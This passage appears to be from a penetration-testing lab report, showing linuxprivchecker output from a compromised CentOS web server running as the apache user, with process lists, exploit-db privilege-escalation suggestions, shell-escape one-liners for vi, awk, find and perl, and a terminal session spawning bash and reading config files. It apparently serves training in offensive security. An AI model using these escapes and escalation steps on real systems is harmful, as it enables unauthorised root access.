root 368 13:34 0:00 [kdmflush]
root 369 13:34 0:00 [bioset]
root 384 13:34 0:00 [xfsalloc]
root 385 13:34 0:00 [xfs_mru_cache]
root 386 13:34 0:00 [xfs-buf/dm-0]
root 387 13:34 0:00 [xfs-data/dm-0]
root 388 13:34 0:00 [xfs-conv/dm-0]
root 389 13:34 0:00 [xfs-cil/dm-0]
root 390 13:34 0:15 [xfsaild/dm-0]
root 458 13:34 0:01 /usr/lib/systemd/systemd-journald
root 481 13:34 0:00 /usr/sbin/lvmetad
root 485 13:34 0:00 /usr/lib/systemd/systemd-udevd
root 551 13:34 0:00 [xfs-buf/sda1]
root 552 13:34 0:00 [xfs-data/sda1]
root 554 13:34 0:00 [xfs-conv/sda1]
root 556 13:34 0:00 [xfs-cil/sda1]
root 558 13:34 0:00 [xfsaild/sda1]
root 570 13:34 0:00 /sbin/auditd

## Page 225

root 594 13:34 0:00 /usr/lib/systemd/systemd-logind
root 595 13:34 0:00 /usr/bin/python
root 597 13:34 0:00 /usr/sbin/rsyslogd
dbus 598 13:34 0:01 /bin/dbus-daemon
root 607 13:34 0:26 /usr/bin/vmtoolsd
root 610 13:34 0:00 /usr/sbin/crond
root 613 13:34 0:00 /sbin/agetty
root 681 13:34 0:00 /usr/sbin/NetworkManager
root 789 13:34 0:00 /usr/sbin/wpa_supplicant
polkitd 790 13:34 0:00 /usr/lib/polkit-1/polkitd
root 1195 13:34 0:04 /usr/bin/python
root 1197 13:34 0:00 /usr/sbin/sshd
root 1200 13:34 0:03 /usr/sbin/httpd
mysql 1275 13:34 0:00 /bin/sh
root 1348 13:34 0:00 nginx:
nginx 1352 13:34 1:34 nginx:
mysql 1747 13:34 0:42 /usr/libexec/mysqld
root 1748 13:34 0:00 /usr/libexec/postfix/master
postfix 1768 13:34 0:00 qmgr
root 2592 13:34 0:00 /usr/sbin/CROND
otrs 2594 13:34 0:00 [sh]
otrs 2600 13:34 0:27 /usr/bin/perl
root 3013 14:20 0:00 [kworker/0:2H]
apache 3432 14:30 0:16 /usr/sbin/httpd
apache 3443 14:30 0:11 /usr/sbin/httpd
apache 3454 14:30 0:04 /usr/sbin/httpd
apache 3469 14:30 0:04 /usr/sbin/httpd
apache 3470 14:30 0:14 /opt/otrs/bin/c
apache 3503 14:30 0:19 /usr/sbin/httpd
apache 3545 14:42 0:04 /opt/otrs/bin/c
apache 3546 14:42 0:14 /usr/sbin/httpd
apache 3547 14:42 0:20 /usr/sbin/httpd
apache 3573 14:42 0:11 /usr/sbin/httpd
apache 3632 14:50 0:00 sh
apache 3633 14:50 0:00 /usr/bin/python
apache 3634 14:50 0:00 /bin/sh
root 3654 14:58 0:00 [kworker/0:0H]
root 3716 15:05 0:00 su
root 3717 15:05 0:00 bash
root 3727 15:08 0:00 python
root 3728 15:08 0:00 /bin/sh
root 3729 15:08 0:00 bash
root 3794 15:25 0:02 [kworker/u2:1]
root 4625 20:13 0:00 [kworker/u2:0]
apache 4672 20:27 0:00 sh
apache 4673 20:27 0:00 /usr/bin/python
apache 4674 20:27 0:00 /bin/sh
apache 4739 20:48 0:00 python
apache 4740 20:48 0:00 /bin/sh
apache 4741 20:49 0:00 /bin/bash
apache 4743 20:49 0:00 /bin/sh

## Page 226

postfix 4980 21:47 0:00 pickup
  apache 5098 22:16 0:00 python
  apache 5099 22:16 0:00 /bin/bash
  apache 5103 22:17 0:00 /bin/sh
  root 5170 22:31 0:00 [kworker/0:2]
  otrs 5179 22:35 0:00 /usr/bin/perl
  otrs 5185 22:35 0:01 /usr/bin/perl
  otrs 5188 22:36 0:01 /usr/bin/perl
  otrs 5192 22:37 0:03 /usr/bin/perl
  apache 5202 22:39 0:00 python
  apache 5203 22:39 0:00 /bin/sh
  root 6674 23:06 0:00 [kworker/0:1]
  root 6692 23:11 0:00 [kworker/0:0]
  apache 6704 23:13 0:00 python
  apache 8036 23:13 0:00 /bin/sh
  apache 8037 23:13 0:00 ps
  apache 8038 23:13 0:00 awk

[+] Apache Version and Modules
  Server version: Apache/2.4.6 (CentOS)
  Server built: Nov 19 2015 21:43:13
  Compiled in modules:
  core.c
  mod_so.c
  http_core.c

[+] Apache Config File

[+] Sudo Version (Check out http://www.exploit-
db.com/search/?action=search&filter_page=1&filter_description=sudo)
  Sudo version 1.8.6p7
  Sudoers policy plugin version 1.8.6p7
  Sudoers file grammar version 42
  Sudoers I/O plugin version 1.8.6p7

[*] IDENTIFYING PROCESSES AND PACKAGES RUNNING AS ROOT OR OTHER SUPERUSER...

  root 284 13:34 0:00 [scsi_tmf_1]
  root 20 13:34 0:00 [kblockd]
  root 18 13:34 0:00 [kintegrityd]
  root 29 13:34 0:00 [khugepaged]
  root 2 13:34 0:00 [kthreadd]
  root 481 13:34 0:00 /usr/sbin/lvmetad
  root 551 13:34 0:00 [xfs-buf/sda1]
  root 6674 23:06 0:00 [kworker/0:1]
  root 260 13:34 0:00 [mpt_poll_0]
  root 94 13:34 0:00 [kauditd]
  root 264 13:34 0:00 [events_power_ef]
  root 389 13:34 0:00 [xfs-cil/dm-0]
  root 556 13:34 0:00 [xfs-cil/sda1]
  root 11 13:34 0:06 [rcuos/0]

## Page 227

root 387 13:34 0:00 [xfs-data/dm-0]
root 263 13:34 0:00 [mpt/0]
root 388 13:34 0:00 [xfs-conv/dm-0]
root 7 13:34 0:00 [migration/0]
root 287 13:34 0:00 [scsi_tmf_2]
root 63 13:34 0:00 [deferwq]
root 3717 15:05 0:00 bash
  Possible Related Packages:
    bash-4.2.46-19.el7.x86_64
root 2592 13:34 0:00 /usr/sbin/CROND
root 27 13:34 0:17 [kswapd0]
root 5170 22:31 0:00 [kworker/0:2]
root 368 13:34 0:00 [kdmflush]
root 3728 15:08 0:00 /bin/sh
root 9 13:34 0:00 [rcuob/0]
root 485 13:34 0:00 /usr/lib/systemd/systemd-udevd
root 280 13:34 0:00 [scsi_tmf_0]
root 3 13:34 0:00 [ksoftirqd/0]
root 610 13:34 0:00 /usr/sbin/crond
root 3794 15:25 0:02 [kworker/u2:1]
root 42 13:34 0:00 [kpsmoused]
root 16 13:34 0:00 [perf]
root 1 13:34 0:03 /usr/lib/systemd/systemd
  Possible Related Packages:
    systemd-219-19.el7.x86_64
    systemd-libs-219-19.el7.x86_64
    systemd-sysv-219-19.el7.x86_64
root 385 13:34 0:00 [xfs_mru_cache]
root 3729 15:08 0:00 bash
  Possible Related Packages:
    bash-4.2.46-19.el7.x86_64
root 286 13:34 0:00 [scsi_eh_2]
root 681 13:34 0:00 /usr/sbin/NetworkManager
  Possible Related Packages:
    NetworkManager-1.0.6-27.el7.x86_64
    NetworkManager-libnm-1.0.6-27.el7.x86_64
    NetworkManager-tui-1.0.6-27.el7.x86_64
root 3654 14:58 0:00 [kworker/0:0H]
root 261 13:34 0:00 [ata_sff]
root 6692 23:11 0:00 [kworker/0:0]
root 281 13:34 0:00 [scsi_eh_1]
root 386 13:34 0:00 [xfs-buf/dm-0]
root 26 13:34 0:00 [khungtaskd]
root 41 13:34 0:00 [kmpath_rdacd]
root 358 13:34 0:00 [kdmflush]
root 558 13:34 0:00 [xfsaild/sda1]
root 31 13:34 0:00 [crypto]
root 1197 13:34 0:00 /usr/sbin/sshd
root 4625 20:13 0:00 [kworker/u2:0]
root 28 13:34 0:00 [ksmd]
root 552 13:34 0:00 [xfs-data/sda1]

## Page 228

root 13 13:34 0:00 [khelper]
root 39 13:34 0:00 [kthrotld]
root 19 13:34 0:00 [bioset]
root 595 13:34 0:00 /usr/bin/python
  Possible Related Packages:
    audit-libs-python-2.4.1-5.el7.x86_64
    dbus-python-1.1.1-9.el7.x86_64
    libselinux-python-2.2.2-6.el7.x86_64
    libsemanage-python-2.1.10-18.el7.x86_64
    newt-python-0.52.15-4.el7.x86_64
    policycoreutils-python-2.2.5-20.el7.x86_64
    python-2.7.5-34.el7.x86_64
    python-IPy-0.75-6.el7.noarch
    python-backports-1.0-8.el7.x86_64
    python-backports-ssl_match_hostname-3.4.0.2-4.el7.noarch
    python-configobj-4.7.2-7.el7.noarch
    python-decorator-3.4.0-3.el7.noarch
    python-iniparse-0.4-9.el7.noarch
    python-libs-2.7.5-34.el7.x86_64
    python-perf-3.10.0-327.4.5.el7.x86_64
    python-pycurl-7.19.0-17.el7.x86_64
    python-pyudev-0.15-7.el7.noarch
    python-setuptools-0.9.8-4.el7.noarch
    python-slip-0.4.0-2.el7.noarch
    python-slip-dbus-0.4.0-2.el7.noarch
    python-urlgrabber-3.10-7.el7.noarch
    rpm-python-4.11.3-17.el7.x86_64
root 279 13:34 0:00 [scsi_eh_0]
root 14 13:34 0:00 [kdevtmpfs]
root 3013 14:20 0:00 [kworker/0:2H]
root 384 13:34 0:00 [xfsalloc]
root 1195 13:34 0:04 /usr/bin/python
  Possible Related Packages:
    audit-libs-python-2.4.1-5.el7.x86_64
    dbus-python-1.1.1-9.el7.x86_64
    libselinux-python-2.2.2-6.el7.x86_64
    libsemanage-python-2.1.10-18.el7.x86_64
    newt-python-0.52.15-4.el7.x86_64
    policycoreutils-python-2.2.5-20.el7.x86_64
    python-2.7.5-34.el7.x86_64
    python-IPy-0.75-6.el7.noarch
    python-backports-1.0-8.el7.x86_64
    python-backports-ssl_match_hostname-3.4.0.2-4.el7.noarch
    python-configobj-4.7.2-7.el7.noarch
    python-decorator-3.4.0-3.el7.noarch
    python-iniparse-0.4-9.el7.noarch
    python-libs-2.7.5-34.el7.x86_64
    python-perf-3.10.0-327.4.5.el7.x86_64
    python-pycurl-7.19.0-17.el7.x86_64
    python-pyudev-0.15-7.el7.noarch
    python-setuptools-0.9.8-4.el7.noarch

## Page 229

python-slip-0.4.0-2.el7.noarch
    python-slip-dbus-0.4.0-2.el7.noarch
    python-urlgrabber-3.10-7.el7.noarch
    rpm-python-4.11.3-17.el7.x86_64
root 1748 13:34 0:00 /usr/libexec/postfix/master
root 570 13:34 0:00 /sbin/auditd
root 1348 13:34 0:00 nginx:
root 30 13:34 0:00 [fsnotify_mark]
root 594 13:34 0:00 /usr/lib/systemd/systemd-logind
root 554 13:34 0:00 [xfs-conv/sda1]
root 613 13:34 0:00 /sbin/agetty
root 8 13:34 0:00 [rcu_bh]
root 359 13:34 0:00 [bioset]
root 21 13:34 0:00 [md]
root 789 13:34 0:00 /usr/sbin/wpa_supplicant
  Possible Related Packages:
    wpa_supplicant-2.0-17.el7_1.x86_64
root 369 13:34 0:00 [bioset]
root 597 13:34 0:00 /usr/sbin/rsyslogd
root 44 13:34 0:00 [ipv6_addrconf]
root 607 13:34 0:26 /usr/bin/vmtoolsd
root 289 13:34 0:00 [ttm_swap]
root 390 13:34 0:15 [xfsaild/dm-0]
root 3727 15:08 0:00 python
  Possible Related Packages:
    audit-libs-python-2.4.1-5.el7.x86_64
    dbus-python-1.1.1-9.el7.x86_64
    libselinux-python-2.2.2-6.el7.x86_64
    libsemanage-python-2.1.10-18.el7.x86_64
    newt-python-0.52.15-4.el7.x86_64
    policycoreutils-python-2.2.5-20.el7.x86_64
    python-2.7.5-34.el7.x86_64
    python-IPy-0.75-6.el7.noarch
    python-backports-1.0-8.el7.x86_64
    python-backports-ssl_match_hostname-3.4.0.2-4.el7.noarch
    python-configobj-4.7.2-7.el7.noarch
    python-decorator-3.4.0-3.el7.noarch
    python-iniparse-0.4-9.el7.noarch
    python-libs-2.7.5-34.el7.x86_64
    python-perf-3.10.0-327.4.5.el7.x86_64
    python-pycurl-7.19.0-17.el7.x86_64
    python-pyudev-0.15-7.el7.noarch
    python-setuptools-0.9.8-4.el7.noarch
    python-slip-0.4.0-2.el7.noarch
    python-slip-dbus-0.4.0-2.el7.noarch
    python-urlgrabber-3.10-7.el7.noarch
    rpm-python-4.11.3-17.el7.x86_64
root 458 13:34 0:01 /usr/lib/systemd/systemd-journald
root 15 13:34 0:00 [netns]
root 3716 15:05 0:00 su
root 1200 13:34 0:03 /usr/sbin/httpd

## Page 230

Possible Related Packages:
      httpd-2.4.6-40.el7.centos.x86_64
      httpd-tools-2.4.6-40.el7.centos.x86_64
  root 10 13:34 0:09 [rcu_sched]
  root 12 13:34 0:02 [watchdog/0]
  root 17 13:34 0:00 [writeback]

[*] ENUMERATING INSTALLED LANGUAGES/TOOLS FOR SPLOIT BUILDING...

[+] Installed Tools
  /usr/bin/awk
  /usr/bin/perl
  /usr/bin/python
  /usr/bin/vi
  /usr/bin/vim
  /usr/bin/find
  /usr/bin/wget

[+] Related Shell Escape Sequences...

  vi-->     :!bash
  vi-->     :set shell=/bin/bash:shell
  vi-->     :!bash
  vi-->     :set shell=/bin/bash:shell
  awk-->       awk 'BEGIN {system("/bin/bash")}'
  find-->      find / -exec /usr/bin/awk 'BEGIN {system("/bin/bash")}' \;
  perl-->      perl -e 'exec "/bin/bash";'

[*] FINDING RELEVENT PRIVILEGE ESCALATION EXPLOITS...

  Note: Exploits relying on a compile/scripting language not detected on this system are marked
with a '**' but should still be tested!

  The following exploits are ranked higher in probability of success because this script detected a
related running process, OS, or mounted file system
  - MySQL 4.x/5.0 User-Defined Function Local Privilege Escalation Exploit || http://www.exploit-
db.com/exploits/1518 || Language=c**

  The following exploits are applicable to this kernel version and should be investigated as well
  - Kernel ia32syscall Emulation Privilege Escalation || http://www.exploit-db.com/exploits/15023
|| Language=c**
  - Sendpage Local Privilege Escalation || http://www.exploit-db.com/exploits/19933 ||
Language=ruby**
  - CAP_SYS_ADMIN to Root Exploit 2 (32 and 64-bit) || http://www.exploit-db.com/exploits/15944
|| Language=c**
  - CAP_SYS_ADMIN to root Exploit || http://www.exploit-db.com/exploits/15916 || Language=c**
  - MySQL 4.x/5.0 User-Defined Function Local Privilege Escalation Exploit || http://www.exploit-
db.com/exploits/1518 || Language=c**
  - open-time Capability file_ns_capable() Privilege Escalation || http://www.exploit-
db.com/exploits/25450 || Language=c**

## Page 231

- open-time Capability file_ns_capable() - Privilege Escalation Vulnerability || http://www.exploit-
db.com/exploits/25307 || Language=c**

Finished
==================================================================================
===============
sh-4.2$ llocoatceat e mmyy..cncfnf

sh: locate: command not found
sh-4.2$ cd cd //ee^^?^?^?^?^?

sh-4.2$ ppwd
wd
/var/tmp
sh-4.2$ ccata t /e/tect/c/mmyy..cncnff

[mysqld]
datadir=/var/lib/mysql
socket=/var/lib/mysql/mysql.sock

max_allowed_packet = 20M
query_cache_size = 32M
innodb_log_file_size = 256M

# Disabling symbolic-links is recommended to prevent assorted security risks
symbolic-links=0
# Settings user and group are ignored when systemd is used.
# If you need to run mysqld under a different user or group,
# customize your systemd unit file for mariadb according to the
# instructions in http://fedoraproject.org/wiki/Systemd

[mysqld_safe]
log-error=/var/log/mariadb/mariadb.log
pid-file=/var/run/mariadb/mariadb.pid

#
# include all files from the config directory
#
!includedir /etc/my.cnf.d

sh-4.2$ ccaat t var/lib/mysql/mysql.sockvar/lib/mysql/mysql.sock

cat: var/lib/mysql/mysql.sock: No such file or directory
sh-4.2$ find / -exec /usr/bin/awk 'BEGIN {system("/bin/bash")}' \;find / -exec /usr/bin/awk 'BEGIN
{system("/bin/bash")}' \;

bash-4.2$ llss

9545 a linuxprivchecker.py result.txt
bash-4.2$

## Page 232

bash-4.2$ cacta t rerseusulltt..ttxxtt

==================================================================================
===============
LINUX PRIVILEGE ESCALATION CHECKER
==================================================================================
===============

[*] GETTING BASIC SYSTEM INFO...

[+] Kernel
  Linux version 3.10.0-327.4.5.el7.x86_64 (builder@kbuilder.dev.centos.org) (gcc version 4.8.3
20140911 (Red Hat 4.8.3-9) (GCC) ) #1 SMP Mon Jan 25 22:07:14 UTC 2016

[+] Hostname
  leftturn.thinc

[+] Operating System
  \S
  Kernel \r on an \m

[*] GETTING NETWORKING INFO...

[+] Interfaces
  ens32: flags=4163<UP,BROADCAST,RUNNING,MULTICAST> mtu 1500
  inet 10.11.1.39 netmask 255.255.0.0 broadcast 10.11.255.255
  inet6 fe80::250:56ff:fe89:58f prefixlen 64 scopeid 0x20<link>
  ether 00:50:56:89:05:8f txqueuelen 1000 (Ethernet)
  RX packets 913318 bytes 135298828 (129.0 MiB)
  RX errors 0 dropped 353 overruns 0 frame 0
  TX packets 978448 bytes 144265274 (137.5 MiB)
  TX errors 0 dropped 0 overruns 0 carrier 0 collisions 0
  lo: flags=73<UP,LOOPBACK,RUNNING> mtu 65536
  inet 127.0.0.1 netmask 255.0.0.0
  inet6 ::1 prefixlen 128 scopeid 0x10<host>
  loop txqueuelen 0 (Local Loopback)
  RX packets 5449691 bytes 558427609 (532.5 MiB)
  RX errors 0 dropped 0 overruns 0 frame 0
  TX packets 5449691 bytes 558427609 (532.5 MiB)
  TX errors 0 dropped 0 overruns 0 carrier 0 collisions 0

[+] Netstat
  Active Internet connections (servers and established)
  Proto Recv-Q Send-Q Local Address         Foreign Address     State   PID/Program name
  tcp     0 0 0.0.0.0:3306         0.0.0.0:*         LISTEN -
  tcp     0 0 0.0.0.0:80          0.0.0.0:*        LISTEN -
  tcp     0 0 0.0.0.0:22          0.0.0.0:*        LISTEN -
  tcp     0 0 127.0.0.1:25         0.0.0.0:*         LISTEN -
  tcp     0 0 127.0.0.1:34750         127.0.0.1:3306      ESTABLISHED -
  tcp     0 0 127.0.0.1:34314         127.0.0.1:3306      ESTABLISHED -
  tcp     0 0 127.0.0.1:34340         127.0.0.1:3306      ESTABLISHED -

## Page 233

tcp    0    0 127.0.0.1:3306        127.0.0.1:34754     ESTABLISHED -
  tcp    0    0 127.0.0.1:3306        127.0.0.1:34340     ESTABLISHED -
  tcp    0    0 127.0.0.1:3306        127.0.0.1:34314     ESTABLISHED -
  tcp    0    0 127.0.0.1:3306        127.0.0.1:34800     ESTABLISHED -
  tcp    0    0 127.0.0.1:3306        127.0.0.1:34312     ESTABLISHED -
  tcp    0    0 127.0.0.1:3306        127.0.0.1:34315     ESTABLISHED -
  tcp    0    0 127.0.0.1:34257        127.0.0.1:3306     ESTABLISHED -
  tcp    0    0 127.0.0.1:3306        127.0.0.1:34313     ESTABLISHED -
  tcp    0    0 127.0.0.1:34310        127.0.0.1:3306     ESTABLISHED -
  tcp    0    0 127.0.0.1:3306        127.0.0.1:34257     ESTABLISHED -
  tcp    0    0 127.0.0.1:34323        127.0.0.1:3306     ESTABLISHED -
  tcp    0    0 127.0.0.1:3306        127.0.0.1:34753     ESTABLISHED -
  tcp    0    0 127.0.0.1:34312        127.0.0.1:3306     ESTABLISHED -
  tcp    0    0 127.0.0.1:34800        127.0.0.1:3306     ESTABLISHED -
  tcp    0    0 127.0.0.1:34313        127.0.0.1:3306     ESTABLISHED -
  tcp    0    0 127.0.0.1:34754        127.0.0.1:3306     ESTABLISHED -
  tcp    0    0 127.0.0.1:34327        127.0.0.1:3306     ESTABLISHED -
  tcp    0    0 127.0.0.1:3306        127.0.0.1:34327     ESTABLISHED -
  tcp    1    0 127.0.0.1:34322        127.0.0.1:3306     CLOSE_WAIT 3632/sh
  tcp    0    0 127.0.0.1:34753        127.0.0.1:3306     ESTABLISHED -
  tcp    0    0 127.0.0.1:3306        127.0.0.1:34310     ESTABLISHED -
  tcp    0    2 10.11.1.39:43525        10.11.0.72:443     ESTABLISHED 4673/python
  tcp    0    0 127.0.0.1:3306        127.0.0.1:34323     ESTABLISHED -
  tcp    0    0 127.0.0.1:3306        127.0.0.1:34750     ESTABLISHED -
  tcp    0    0 10.11.1.39:59582        10.11.0.39:4444     CLOSE_WAIT 3633/python
  tcp    0    0 127.0.0.1:34315        127.0.0.1:3306     ESTABLISHED 4672/sh
  tcp6    0    0 :::80         :::*             LISTEN -
  tcp6    0    0 :::8080         :::*             LISTEN -
  tcp6    0    0 :::22         :::*             LISTEN -
  tcp6    0    0 ::1:25         :::*             LISTEN -

[+] Route
  Kernel IP routing table
  Destination Gateway         Genmask   Flags Metric Ref Use Iface
  default     master.thinc.lo 0.0.0.0 UG 100 0        0 ens32
  10.11.0.0    0.0.0.0    255.255.0.0 U 100 0        0 ens32

[*] GETTING FILESYSTEM INFO...

[+] Mount results
  /dev/mapper/centos-root on / type xfs (rw,relatime,attr2,inode64,noquota)
  devtmpfs on /dev type devtmpfs (rw,nosuid,size=498384k,nr_inodes=124596,mode=755)
  tmpfs on /dev/shm type tmpfs (rw,nosuid,nodev)
  devpts on /dev/pts type devpts (rw,nosuid,noexec,relatime,gid=5,mode=620,ptmxmode=000)
  hugetlbfs on /dev/hugepages type hugetlbfs (rw,relatime)
  mqueue on /dev/mqueue type mqueue (rw,relatime)
  proc on /proc type proc (rw,nosuid,nodev,noexec,relatime)
  systemd-1 on /proc/sys/fs/binfmt_misc type autofs
(rw,relatime,fd=25,pgrp=1,timeout=300,minproto=5,maxproto=5,direct)
  sysfs on /sys type sysfs (rw,nosuid,nodev,noexec,relatime)
  securityfs on /sys/kernel/security type securityfs (rw,nosuid,nodev,noexec,relatime)

## Page 234

tmpfs on /sys/fs/cgroup type tmpfs (ro,nosuid,nodev,noexec,mode=755)
  cgroup on /sys/fs/cgroup/systemd type cgroup
(rw,nosuid,nodev,noexec,relatime,xattr,release_agent=/usr/lib/systemd/systemd-cgroups-
agent,name=systemd)
  cgroup on /sys/fs/cgroup/cpu,cpuacct type cgroup
(rw,nosuid,nodev,noexec,relatime,cpuacct,cpu)
  cgroup on /sys/fs/cgroup/memory type cgroup (rw,nosuid,nodev,noexec,relatime,memory)
  cgroup on /sys/fs/cgroup/net_cls type cgroup (rw,nosuid,nodev,noexec,relatime,net_cls)
  cgroup on /sys/fs/cgroup/freezer type cgroup (rw,nosuid,nodev,noexec,relatime,freezer)
  cgroup on /sys/fs/cgroup/hugetlb type cgroup (rw,nosuid,nodev,noexec,relatime,hugetlb)
  cgroup on /sys/fs/cgroup/cpuset type cgroup (rw,nosuid,nodev,noexec,relatime,cpuset)
  cgroup on /sys/fs/cgroup/devices type cgroup (rw,nosuid,nodev,noexec,relatime,devices)
  cgroup on /sys/fs/cgroup/perf_event type cgroup (rw,nosuid,nodev,noexec,relatime,perf_event)
  cgroup on /sys/fs/cgroup/blkio type cgroup (rw,nosuid,nodev,noexec,relatime,blkio)
  pstore on /sys/fs/pstore type pstore (rw,nosuid,nodev,noexec,relatime)
  configfs on /sys/kernel/config type configfs (rw,relatime)
  debugfs on /sys/kernel/debug type debugfs (rw,relatime)
  tmpfs on /run type tmpfs (rw,nosuid,nodev,mode=755)
  /dev/sda1 on /boot type xfs (rw,relatime,attr2,inode64,noquota)
  /dev/mapper/centos-root on /tmp type xfs (rw,relatime,attr2,inode64,noquota)
  /dev/mapper/centos-root on /var/tmp type xfs (rw,relatime,attr2,inode64,noquota)
  tmpfs on /run/user/1004 type tmpfs
(rw,nosuid,nodev,relatime,size=101720k,mode=700,uid=1004,gid=1004)
  tmpfs on /run/user/0 type tmpfs (rw,nosuid,nodev,relatime,size=101720k,mode=700)
  binfmt_misc on /proc/sys/fs/binfmt_misc type binfmt_misc (rw,relatime)

[+] fstab entries
  #
  # /etc/fstab
  # Created by anaconda on Fri Feb 5 02:24:38 2016
  #
  # Accessible filesystems, by reference, are maintained under '/dev/disk'
  # See man pages fstab(5), findfs(8), mount(8) and/or blkid(8) for more info
  #
  /dev/mapper/centos-root /                xfs defaults      00
  UUID=2c61a40f-03ff-4807-94e6-394a9f730b25 /boot                  xfs defaults   00
  /dev/mapper/centos-swap swap                 swap defaults      00

[+] Scheduled cron jobs
  -rw-------. 1 root root 0 Jul 27 2015 /etc/cron.deny
  -rw-r--r--. 1 root root 451 Jun 9 2014 /etc/crontab
  /etc/cron.d:
  total 16
  drwxr-xr-x. 2 root root 20 Feb 5 2016 .
  drwxr-xr-x. 80 root root 8192 May 7 2016 ..
  -rw-r--r--. 1 root root 128 Jul 27 2015 0hourly
  /etc/cron.daily:
  total 24
  drwxr-xr-x. 2 root root 62 Feb 5 2016 .
  drwxr-xr-x. 80 root root 8192 May 7 2016 ..
  -rwxr-xr-x. 1 root root 332 Dec 3 2015 0yum-daily.cron

## Page 235

-rwx------. 1 root root 180 Jul 31 2013 logrotate
  -rwxr-xr-x. 1 root root 618 Mar 17 2014 man-db.cron
  /etc/cron.hourly:
  total 20
  drwxr-xr-x. 2 root root 44 Feb 5 2016 .
  drwxr-xr-x. 80 root root 8192 May 7 2016 ..
  -rwxr-xr-x. 1 root root 392 Jul 27 2015 0anacron
  -rwxr-xr-x. 1 root root 362 Dec 3 2015 0yum-hourly.cron
  /etc/cron.monthly:
  total 12
  drwxr-xr-x. 2 root root 6 Jun 9 2014 .
  drwxr-xr-x. 80 root root 8192 May 7 2016 ..
  /etc/cron.weekly:
  total 12
  drwxr-xr-x. 2 root root 6 Jun 9 2014 .
  drwxr-xr-x. 80 root root 8192 May 7 2016 ..

[+] Writable cron dirs


[*] ENUMERATING USER AND ENVIRONMENTAL INFO...

[+] Logged in User Activity
  23:13:06 up 9:38, 0 users, load average: 0.08, 0.04, 0.05
  USER TTY FROM               LOGIN@ IDLE JCPU PCPU WHAT

[+] Super Users Found:
  root

[+] Environment
  PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin
  LC_MESSAGES=POSIX
  _=/usr/bin/env
  PWD=/var/tmp
  LANG=C
  NOTIFY_SOCKET=/run/systemd/notify
  SHLVL=9

[+] Root and current user history (depends on privs)

[+] Sudoers (privileged)

[+] All users
  root:x:0:0:root:/root:/bin/bash
  bin:x:1:1:bin:/bin:/sbin/nologin
  daemon:x:2:2:daemon:/sbin:/sbin/nologin
  adm:x:3:4:adm:/var/adm:/sbin/nologin
  lp:x:4:7:lp:/var/spool/lpd:/sbin/nologin
  sync:x:5:0:sync:/sbin:/bin/sync
  shutdown:x:6:0:shutdown:/sbin:/sbin/shutdown
  halt:x:7:0:halt:/sbin:/sbin/halt

## Page 236

mail:x:8:12:mail:/var/spool/mail:/sbin/nologin
  operator:x:11:0:operator:/root:/sbin/nologin
  games:x:12:100:games:/usr/games:/sbin/nologin
  ftp:x:14:50:FTP User:/var/ftp:/sbin/nologin
  nobody:x:99:99:Nobody:/:/sbin/nologin
  avahi-autoipd:x:170:170:Avahi IPv4LL Stack:/var/lib/avahi-autoipd:/sbin/nologin
  dbus:x:81:81:System message bus:/:/sbin/nologin
  polkitd:x:999:998:User for polkitd:/:/sbin/nologin
  tss:x:59:59:Account used by the trousers package to sandbox the tcsd
daemon:/dev/null:/sbin/nologin
  postfix:x:89:89::/var/spool/postfix:/sbin/nologin
  sshd:x:74:74:Privilege-separated SSH:/var/empty/sshd:/sbin/nologin
  jerry:x:1003:1003:jerry:/var/jerry:/bin/bash
  systemd-bus-proxy:x:998:996:systemd Bus Proxy:/:/sbin/nologin
  systemd-network:x:997:995:systemd Network Management:/:/sbin/nologin
  apache:x:48:48:Apache:/usr/share/httpd:/sbin/nologin
  mysql:x:27:27:MariaDB Server:/var/lib/mysql:/sbin/nologin
  otrs:x:1004:1004:OTRS user:/opt/otrs/:/bin/bash
  nginx:x:996:993:Nginx web server:/var/lib/nginx:/sbin/nologin

[+] Current User
  apache

[+] Current User ID
  uid=48(apache) gid=48(apache) groups=48(apache)

[*] ENUMERATING FILE AND DIRECTORY PERMISSIONS/CONTENTS...

[+] World Writeable Directories for User/Group 'Root'
  drwxrwxrwt 2 root root 40 May 7 2016 /dev/mqueue
  drwxrwxrwt 2 root root 40 May 7 2016 /dev/shm
  drwxrwxrwt 0 root root 6 May 7 2016 /tmp
  drwxrwxrwt 2 root root 68 Apr 9 23:13 /var/tmp

[+] World Writeable Directories for Users other than Root

[+] World Writable Files
  --w--w--w- 1 root root 0 May 7 2016 /sys/fs/cgroup/blkio/cgroup.event_control
  --w--w--w- 1 root root 0 May 7 2016 /sys/fs/cgroup/perf_event/cgroup.event_control
  --w--w--w- 1 root root 0 May 7 2016 /sys/fs/cgroup/devices/cgroup.event_control
  --w--w--w- 1 root root 0 May 7 2016 /sys/fs/cgroup/cpuset/cgroup.event_control
  --w--w--w- 1 root root 0 May 7 2016 /sys/fs/cgroup/hugetlb/cgroup.event_control
  --w--w--w- 1 root root 0 May 7 2016 /sys/fs/cgroup/freezer/cgroup.event_control
  --w--w--w- 1 root root 0 May 7 2016 /sys/fs/cgroup/net_cls/cgroup.event_control
  --w--w--w- 1 root root 0 May 7 2016 /sys/fs/cgroup/memory/cgroup.event_control
  --w--w--w- 1 root root 0 May 7 2016 /sys/fs/cgroup/cpu,cpuacct/cgroup.event_control
  --w--w--w- 1 root root 0 Apr 9 15:05 /sys/fs/cgroup/systemd/user.slice/user-0.slice/session-
c1.scope/cgroup.event_control
  --w--w--w- 1 root root 0 Apr 9 14:01 /sys/fs/cgroup/systemd/user.slice/user-
0.slice/cgroup.event_control

## Page 237

--w--w--w- 1 root root 0 May 7 2016 /sys/fs/cgroup/systemd/user.slice/user-1004.slice/session-
2.scope/cgroup.event_control
  --w--w--w- 1 root root 0 May 7 2016 /sys/fs/cgroup/systemd/user.slice/user-
1004.slice/cgroup.event_control
  --w--w--w- 1 root root 0 May 7 2016 /sys/fs/cgroup/systemd/user.slice/cgroup.event_control
  --w--w--w- 1 root root 0 Apr 9 14:57 /sys/fs/cgroup/systemd/system.slice/proc-sys-fs-
binfmt_misc.mount/cgroup.event_control
  --w--w--w- 1 root root 0 Apr 9 14:30 /sys/fs/cgroup/systemd/system.slice/run-user-
0.mount/cgroup.event_control
  --w--w--w- 1 root root 0 Apr 9 13:49 /sys/fs/cgroup/systemd/system.slice/run-user-
1004.mount/cgroup.event_control
  --w--w--w- 1 root root 0 May 7 2016
/sys/fs/cgroup/systemd/system.slice/network.service/cgroup.event_control
  --w--w--w- 1 root root 0 May 7 2016
/sys/fs/cgroup/systemd/system.slice/httpd.service/cgroup.event_control
  --w--w--w- 1 root root 0 May 7 2016
/sys/fs/cgroup/systemd/system.slice/mariadb.service/cgroup.event_control
